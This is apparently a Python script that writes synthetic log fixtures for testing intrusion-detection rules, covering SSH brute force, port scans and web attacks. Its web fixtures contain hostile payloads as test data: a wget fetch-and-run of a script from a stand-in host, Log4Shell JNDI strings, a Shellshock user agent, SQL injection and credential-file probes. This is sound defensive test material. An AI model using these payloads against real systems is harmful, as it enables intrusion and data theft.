"""Writes rules/testdata: python3 scripts/gen_testdata.py rules/testdata. Documentation IP ranges only (RFC 5737 / 3849)."""
import json, os, sys
from datetime import datetime, timedelta, timezone

out = sys.argv[1]
T0 = datetime(2026, 12, 1, 10, 0, 0, tzinfo=timezone.utc)
HOST = "vmi000000"


def ts(i, step=1):
    return (T0 + timedelta(seconds=i * step)).isoformat(timespec="microseconds")


def auth(i, prog, msg, step=1):
    return f"{ts(i, step)} {HOST} {prog}[{1000 + i}]: {msg}"


def ufw(i, src, dpt, step=1, proto="TCP"):
    return (f"{ts(i, step)} {HOST} kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:50:56:aa:bb:cc:00:11:22:33:44:55:08:00 "
            f"SRC={src} DST=192.0.2.1 LEN=44 TOS=0x00 PREC=0x00 TTL=242 ID=54321 PROTO={proto} SPT=51234 DPT={dpt} "
            f"WINDOW=1024 RES=0x00 SYN URGP=0 ")


def f2b(i, msg):
    t = (T0 + timedelta(seconds=i)).strftime("%Y-%m-%d %H:%M:%S")
    return f"{t},123 fail2ban.actions        [811]: NOTICE  [sshd] {msg}"


def web(i, path, status=404, ip="203.0.113.50", method="GET", ua="Mozilla/5.0", via="cloudflare", step=1):
    rec = {
        "ClientHost": "172.70.1.10" if via == "cloudflare" else ip,
        "RequestHost": "portfolio.example.org",
        "RequestMethod": method,
        "RequestPath": path,
        "DownstreamStatus": status,
        "RouterName": "apps-portfolio@kubernetes",
        "StartUTC": (T0 + timedelta(seconds=i * step)).isoformat().replace("+00:00", "Z"),
        "request_User-Agent": ua,
    }
    if via == "cloudflare":
        rec["request_Cf-Connecting-Ip"] = ip
    return json.dumps(rec)


files = {}


def put(rule, kind, source, lines, expect=None):
    head = f"# source: {source}\n" + (f"# expect: {expect}\n" if expect is not None else "")
    files[f"{rule}.{kind}.log"] = head + "\n".join(lines) + "\n"


A, B = "203.0.113.7", "198.51.100.23"

# --- SSH -------------------------------------------------------------------------
put("ssh-bruteforce", "hit", "auth",
    [auth(i, "sshd", f"Connection closed by authenticating user root {A} port {40000 + i} [preauth]", 20) for i in range(6)] +
    [auth(6 + i, "sshd", f"Invalid user admin{i} from {A} port {41000 + i}", 20) for i in range(4)])
put("ssh-bruteforce", "miss", "auth",
    # nine in five minutes: one short
    [auth(i, "sshd", f"Connection closed by authenticating user root {A} port {40000 + i} [preauth]", 30) for i in range(9)] +
    # ten, but spread over an hour
    [auth(100 + i, "sshd", f"Invalid user test from {B} port {42000 + i}", 400) for i in range(10)])

users = ["admin", "ubuntu", "oracle", "git", "postgres", "test"]
put("ssh-password-spraying", "hit", "auth",
    [auth(i, "sshd", f"Invalid user {u} from {A} port {43000 + i}", 30) for i, u in enumerate(users)])
put("ssh-password-spraying", "miss", "auth",
    [auth(i, "sshd", f"Invalid user admin from {A} port {43000 + i}", 30) for i in range(8)])

put("ssh-service-scan", "hit", "auth",
    [auth(0, "sshd", f"banner exchange: Connection from {A} port 50000: invalid format")] +
    [auth(1 + i, "sshd", f"Connection closed by {A} port {50001 + i} [preauth]", 30) for i in range(3)] +
    [auth(5, "sshd", f"Unable to negotiate with {A} port 50010: no matching key exchange method found.")])
put("ssh-service-scan", "miss", "auth",
    [auth(i, "sshd", f"Connection closed by {A} port {50001 + i} [preauth]", 30) for i in range(4)])

KEY = "ED25519 SHA256:AAAAexampleexampleexampleexampleexampleexa"
put("ssh-login-new-address", "hit", "auth",
    [auth(0, "sshd", f"Accepted publickey for root from {A} port 1335 ssh2: {KEY}")])
put("ssh-login-new-address", "miss", "auth",
    # five logins from one address in a day: only the first is new
    [auth(i, "sshd", f"Accepted publickey for root from {A} port {1335 + i} ssh2: {KEY}", 3600) for i in range(5)],
    expect=1)

put("ssh-password-login", "hit", "auth",
    [auth(0, "sshd", f"Accepted password for root from {A} port 1335 ssh2")])
put("ssh-password-login", "miss", "auth",
    [auth(0, "sshd", f"Accepted publickey for root from {A} port 1335 ssh2: {KEY}"),
     auth(1, "sshd", f"Failed password for root from {B} port 2222 ssh2")])

put("local-account-created", "hit", "auth",
    [auth(0, "useradd", "new user: name=backdoor, UID=1001, GID=1001, home=/home/backdoor, shell=/bin/bash, from=/dev/pts/0")])
put("local-account-created", "miss", "auth",
    [auth(0, "useradd", "new user: name=_chrony, UID=111, GID=112, home=/var/lib/chrony, shell=/usr/sbin/nologin, from=none"),
     auth(1, "useradd", "new user: name=systemd-coredump, UID=998, GID=998, home=/, shell=/usr/sbin/nologin, from=none")])

put("account-password-changed", "hit", "auth",
    [auth(0, "passwd", "pam_unix(passwd:chauthtok): password changed for root")])
put("account-password-changed", "miss", "auth",
    [auth(0, "sshd", f"Accepted publickey for root from {A} port 1335 ssh2: {KEY}")])

# --- firewall ----------------------------------------------------------------------
put("port-scan", "hit", "firewall", [ufw(i, A, 1000 + i * 7, 3) for i in range(16)])
put("port-scan", "miss", "firewall",
    [ufw(i, A, 3389, 3) for i in range(30)] +           # one port, many packets
    [ufw(100 + i, B, 2000 + i, 3600) for i in range(20)])  # many ports, one an hour

put("container-api-probe", "hit", "firewall", [ufw(0, A, 6443), ufw(1, B, 2375)])
put("container-api-probe", "miss", "firewall", [ufw(0, A, 8443), ufw(1, A, 64430)])

put("database-port-probe", "hit", "firewall", [ufw(0, A, 5432), ufw(1, B, 6379)])
put("database-port-probe", "miss", "firewall", [ufw(0, A, 5433), ufw(1, A, 3389)])

put("fail2ban-ban", "hit", "fail2ban", [f2b(0, f"Ban {A}")])
put("fail2ban-ban", "miss", "fail2ban", [f2b(0, f"Found {A} - 2026-12-01 10:00:00"), f2b(1, f"Unban {A}")])

# --- web ----------------------------------------------------------------------------
put("web-sensitive-file-probe", "hit", "web",
    [web(0, "/.env"), web(1, "/.git/config"), web(2, "/backup.sql"), web(3, "/.aws/credentials", 403)])
put("web-sensitive-file-probe", "miss", "web",
    [web(0, "/projects/environment", 200), web(1, "/about", 200), web(2, "/.well-known/acme-challenge/x", 200)])

put("web-sensitive-file-served", "hit", "web", [web(0, "/.env", 200)])
put("web-sensitive-file-served", "miss", "web", [web(0, "/.env", 404), web(1, "/.git/HEAD", 403)])

put("web-cms-probe", "hit", "web",
    [web(0, "/wp-login.php"), web(1, "/xmlrpc.php", 405), web(2, "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php")])
put("web-cms-probe", "miss", "web", [web(0, "/projects/platform", 200), web(1, "/img/php-logo.webp", 200)])

put("web-path-traversal", "hit", "web",
    [web(0, "/static/../../../../etc/passwd", 400), web(1, "/download?file=../../app/config", 400)])
put("web-path-traversal", "miss", "web", [web(0, "/docs/getting-started", 200), web(1, "/a..b", 404)])

put("web-sql-injection", "hit", "web",
    [web(0, "/products?id=1 UNION SELECT username,password FROM users", 500),
     web(1, "/search?q=' OR '1'='1", 200),
     web(2, "/item?id=1 AND SLEEP(5)", 200)])
put("web-sql-injection", "miss", "web",
    [web(0, "/search?q=select a union rep", 200), web(1, "/blog/selecting-a-database", 200)])

put("web-command-injection", "hit", "web",
    [web(0, "/cgi?cmd=;wget http://198.51.100.9/x.sh", 404),
     web(1, "/?x=${jndi:ldap://198.51.100.9/a}", 404),
     web(2, "/shell?cd /tmp | sh", 404)])
put("web-command-injection", "miss", "web",
    [web(0, "/projects/shell-scripts", 200), web(1, "/search?q=bash tips", 200)])

put("web-exploit-user-agent", "hit", "web",
    [web(0, "/", 200, ua="${jndi:ldap://198.51.100.9/a}"), web(1, "/", 200, ua="() { :; }; /bin/bash -c 'id'")])
put("web-exploit-user-agent", "miss", "web",
    [web(0, "/", 200, ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")])

put("web-spring-actuator-probe", "hit", "web",
    [web(0, "/actuator/env", 403), web(1, "/heapdump"), web(2, "/actuator")])
put("web-spring-actuator-probe", "miss", "web", [web(0, "/projects/actuators", 404), web(1, "/environment", 404)])

put("web-scanner-tool", "hit", "web",
    [web(0, "/", 200, ua="sqlmap/1.8.2#stable (https://sqlmap.org)"), web(1, "/", 404, ua="Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"),
     web(2, "/.env", 404, ua="Mozilla/5.0 (l9scan/2.0.1; +https://leakix.net)")])
put("web-scanner-tool", "miss", "web",
    [web(0, "/", 200, ua="Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15")])

put("web-404-burst", "hit", "web", [web(i, f"/path{i}", 404, step=1) for i in range(31)])
put("web-404-burst", "miss", "web",
    [web(i, f"/path{i}", 404, step=5) for i in range(29)] +          # 29 in a minute and a half: never 30 in one
    [web(200 + i, "/", 200, ip=B) for i in range(40)])              # lots of requests, all found

put("web-direct-to-origin", "hit", "web",
    [web(0, "/", 404, ip=A, via="direct"), web(1, "/", 404, ip=A, via="direct")])
put("web-direct-to-origin", "miss", "web",
    [web(0, "/", 200, ip=A), web(1, "/", 200, ip="10.42.0.12", via="internal")])

put("web-login-bruteforce", "hit", "web",
    [web(i, "/login", 302, method="POST", step=5) for i in range(20)])
put("web-login-bruteforce", "miss", "web",
    [web(i, "/login", 302, method="POST", step=60) for i in range(20)] +   # one a minute: 5 per window
    [web(100 + i, "/login", 200, method="GET") for i in range(30)])         # just loading the page

os.makedirs(out, exist_ok=True)
for name, body in files.items():
    with open(os.path.join(out, name), "w", encoding="utf-8", newline="\n") as f:
        f.write(body)
print(len(files), "files")
